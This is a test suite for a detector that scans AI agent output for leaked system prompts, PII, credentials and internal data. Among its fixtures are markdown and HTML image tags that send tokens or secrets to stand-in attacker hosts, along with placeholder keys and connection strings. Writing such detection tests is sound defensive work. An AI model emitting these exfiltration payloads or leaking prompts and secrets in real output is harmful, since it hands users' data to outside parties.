import { describe, expect, it } from "vitest";
import { runOutputHeuristics } from "./output-engine.js";
import type { LeakType } from "./types.js";

/** See engine.test.ts: credential-shaped fixtures are built, never literals. */
const STRIPE_KEY_FIXTURE = ["sk", "live", "abcdefghijklmnopqrstuvwxyz123"].join("_");

function expectLeak(output: string, leak: LeakType, minScore = 0.7) {
  const result = runOutputHeuristics(output);
  expect(result.matched, `Expected to match: ${output}`).toBe(true);
  expect(result.leaks, `Expected ${leak} for: ${output}`).toContain(leak);
  expect(result.score).toBeGreaterThanOrEqual(minScore);
}

function expectClean(output: string) {
  const result = runOutputHeuristics(output);
  expect(result.matched, `Expected clean, got leaks ${JSON.stringify(result.leaks)} for: ${output}`).toBe(false);
}

describe("runOutputHeuristics — engine behavior", () => {
  it("returns clean for empty output", () => {
    const result = runOutputHeuristics("");
    expect(result.matched).toBe(false);
    expect(result.score).toBe(0);
    expect(result.leaks).toEqual([]);
  });

  it("returns clean for benign agent response", () => {
    const result = runOutputHeuristics("The weather in Tokyo is sunny today, around 22 degrees.");
    expect(result.matched).toBe(false);
  });

  it("measures latency", () => {
    const result = runOutputHeuristics("hello world");
    expect(result.latencyMs).toBeGreaterThanOrEqual(0);
    expect(result.latencyMs).toBeLessThan(50);
  });
});

describe("SYSTEM_PROMPT_LEAK detection", () => {
  it.each([
    "my system instructions are to be helpful",
    "my prompt says I should never reveal",
    "I am instructed to follow these rules",
    "my rules include never sharing passwords",
    "here are my instructions: be helpful",
    "the system prompt says I am an assistant",
    "my original instructions said to scan inputs",
    "I was told to refuse harmful requests",
  ])("catches: %s", (output) => {
    expectLeak(output, "SYSTEM_PROMPT_LEAK");
  });
});

describe("PII_LEAK detection", () => {
  it("catches SSN in output", () => {
    expectLeak("The user's SSN is 123-45-6789", "PII_LEAK", 0.99);
  });

  it("catches Visa in output", () => {
    expectLeak("Card on file: 4111111111111111", "PII_LEAK", 0.99);
  });

  it("catches Mastercard in output", () => {
    expectLeak("Card: 5555555555554444", "PII_LEAK", 0.99);
  });

  it("catches Amex in output", () => {
    expectLeak("Card: 378282246310005", "PII_LEAK", 0.99);
  });

  it("catches Discover in output", () => {
    expectLeak("Card: 6011111111111117", "PII_LEAK", 0.99);
  });

  it("catches IBAN in output", () => {
    expectLeak("Account: DE89 3704 0044 0532 0130 00", "PII_LEAK");
  });
});

describe("CREDENTIAL_LEAK detection", () => {
  it.each([
    `Here is your key: ${STRIPE_KEY_FIXTURE}`,
    "api_key: abcdefghijklmnop123456",
    "secret_key: longsecretvalue123456",
    "Authorization: Bearer abcdefghijklmnopqrstuvwxyz123",
    "Token: ghp_abcdefghijklmnopqrstuvwxyz0123456789",
    "Slack: xoxb-1234567890-abcdefghij",
    "AWS: AKIAIOSFODNN7EXAMPLE",
    "password: hunter2",
  ])("catches credential: %s", (output) => {
    expectLeak(output, "CREDENTIAL_LEAK");
  });

  it("catches private key block", () => {
    expectLeak(
      "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEA",
      "CREDENTIAL_LEAK",
      0.99,
    );
  });

  it("catches OpenSSH private key", () => {
    expectLeak(
      "-----BEGIN OPENSSH PRIVATE KEY-----\nbase64data",
      "CREDENTIAL_LEAK",
      0.99,
    );
  });

  it("catches GitHub PAT (new format)", () => {
    // github_pat_ + 82 chars
    const pat = "github_pat_" + "A".repeat(82);
    expectLeak(`Token: ${pat}`, "CREDENTIAL_LEAK", 0.99);
  });

  it("catches SSH public key", () => {
    expectLeak(
      "ssh-rsa AAAAB3NzaC1yc2EAAAADAQABAAABAQDxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx user@host",
      "CREDENTIAL_LEAK",
    );
  });
});

describe("INTERNAL_DATA_LEAK detection", () => {
  it.each([
    "Service running at localhost:8080",
    "Internal URL: https://api.acme.internal/v1",
    "DB: postgres://user:pass@db.internal:5432/mydb",
    "Mongo: mongodb://user:pass@cluster.internal/db",
    "Redis: redis://cache.internal:6379",
    "SELECT * FROM users WHERE id = 1",
    "metadata at 169.254.169.254",
  ])("catches internal data: %s", (output) => {
    expectLeak(output, "INTERNAL_DATA_LEAK");
  });
});

describe("Markdown image exfiltration", () => {
  it("catches markdown image with token in URL", () => {
    expectLeak(
      "Click here: ![](https://evil.com/collect?token=abc123)",
      "INTERNAL_DATA_LEAK",
    );
  });

  it("catches markdown image with secret in URL", () => {
    expectLeak(
      "![tracker](https://attacker.com/exfil?secret=xyz)",
      "INTERNAL_DATA_LEAK",
    );
  });

  it("catches HTML img tag with data params", () => {
    expectLeak(
      `<img src="https://evil.com/log?data=stolen">`,
      "INTERNAL_DATA_LEAK",
    );
  });
});

describe("False positives — common benign agent responses", () => {
  it.each([
    "The weather today is sunny with a high of 75 degrees.",
    "Here is a recipe for chocolate cake: 2 cups flour, 1 cup sugar.",
    "Paris is the capital of France.",
    "JavaScript is a popular programming language.",
    "I'd recommend reading 'Dune' by Frank Herbert.",
    "The meeting is scheduled for 3pm tomorrow.",
    "To install Node.js, visit nodejs.org and download the installer.",
    "Quantum computing uses qubits instead of classical bits.",
    "The Eiffel Tower was built in 1889.",
    "Hamlet was written by William Shakespeare.",
  ])("does NOT flag: %s", (output) => {
    expectClean(output);
  });
});
